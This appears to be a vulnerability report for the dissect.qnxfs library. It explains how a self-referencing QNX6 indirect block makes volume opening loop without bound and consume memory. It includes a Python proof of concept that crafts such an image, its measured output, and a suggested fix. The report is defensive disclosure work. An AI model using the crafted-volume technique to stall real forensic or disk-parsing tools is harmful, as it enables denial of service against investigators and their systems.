# QNX6: a crafted block tree makes opening the volume read without end

**dissect.qnxfs `main`** (b3a0f3e)

`_generate_dataruns` walks a QNX6 block tree (a file's, and the superblock's inode table and long-name file) by
reading every pointer of every indirect block and walking each one down, with nothing that bounds the walk:

- the same indirect block may be read any number of times, so an indirect block whose pointers name itself is
  walked as a tree of 256 (with 1 KiB blocks) branches per level;
- what is left of the size is only counted down at the leaves, and each indirect block's subtree starts again with
  the whole size, so every branch produces up to the file's whole run list;
- the number of levels is not checked against `QNX6_PTR_MAX_LEVELS`, nor a pointer against the file system's
  blocks.

On a volume QNX wrote this is harmless, as unused pointers are `0xFFFFFFFF` and end the walk. On a crafted one, the
inode table is walked this way in `QNX6.__init__`, so opening the volume never returns, and memory grows with the
run list it builds. `dissect.target` opens a volume as `qnxfs` once `is_qnxfs` finds the QNX6 magic (on
`dissect.target` 26139e5), so such a volume anywhere on a disk stalls whatever opens that disk's file systems.

## How this was checked

On `main`, with the repository's own `tests/_data/qnx6-le.bin.gz`: the inode table's root node given one pointer,
to an unused block whose 256 pointers all name that block itself, at 1 to 4 levels (4 is within
`QNX6_PTR_MAX_LEVELS`, 5). Reads are counted, and stopped at 1,000,000:

```python
import gzip, io, struct, time
from dissect.qnxfs.qnx6 import QNX6

original = gzip.open("tests/_data/qnx6-le.bin.gz").read()

def crafted(levels):
    data = bytearray(original)
    sb = 0x2000
    blocks, size = struct.unpack_from("<I", data, sb + 60)[0], struct.unpack_from("<I", data, sb + 48)[0]
    spare = 400                                          # an unused block: its pointers all name itself
    at = (sb + 0x1000) + spare * size
    data[at:at + size] = struct.pack("<I", spare) * (size // 4)
    for copy in (sb, sb + 0x1000 + blocks * size):       # both superblocks
        struct.pack_into("<16I", data, copy + 80, spare, *[0xFFFFFFFF] * 15)   # Inode.ptr
        data[copy + 144] = levels                        # Inode.levels
    return bytes(data)

class Counted(io.BytesIO):
    reads = 0
    def read(self, n=-1):
        self.reads += 1
        if self.reads > 1_000_000:
            raise RuntimeError("stopped after 1,000,000 reads")
        return super().read(n)

for levels in (1, 2, 3, 4):
    fh, began = Counted(crafted(levels)), time.monotonic()
    try:
        fs = QNX6(fh)
        print(levels, len(fs._inodes.runlist), fh.reads, f"{time.monotonic() - began:.1f}s")
    except RuntimeError as exc:
        print(levels, exc, f"{time.monotonic() - began:.1f}s")
# 1 8 11 0.0s
# 2 2048 267 0.0s
# 3 524288 65803 0.2s
# 4 stopped after 1,000,000 reads 3.3s
```

The inode table is 8 KiB, 8 blocks: at 3 levels its run list holds 524,288 entries, and at 4 the open has not
finished after a million reads. At 5 levels it is 256 times more again. A file's own tree (`di_filelevels`, through
`dataruns()` and `open()`) is walked the same way.

Linux's qnx6 driver maps one block at a time (`qnx6_block_map` in `fs/qnx6/inode.c`): a lookup reads at most one
indirect block per level, so a looping tree costs it no more than a sound one. It also refuses a first superblock
whose `Inode` or `Longfile` root has more than `QNX6_PTR_MAX_LEVELS` levels (`qnx6_fill_super`).

## Suggested fix

In `_generate_dataruns`:

- refuse more than `QNX6_PTR_MAX_LEVELS` levels;
- share what is left of the blocks the size needs across the whole walk, and stop reading indirect blocks once it
  is reached;
- read no indirect block twice in one tree, and refuse a pointer at or past `sb_num_blocks`.

I can open a pull request with this and a test built the same way, if that is welcome.
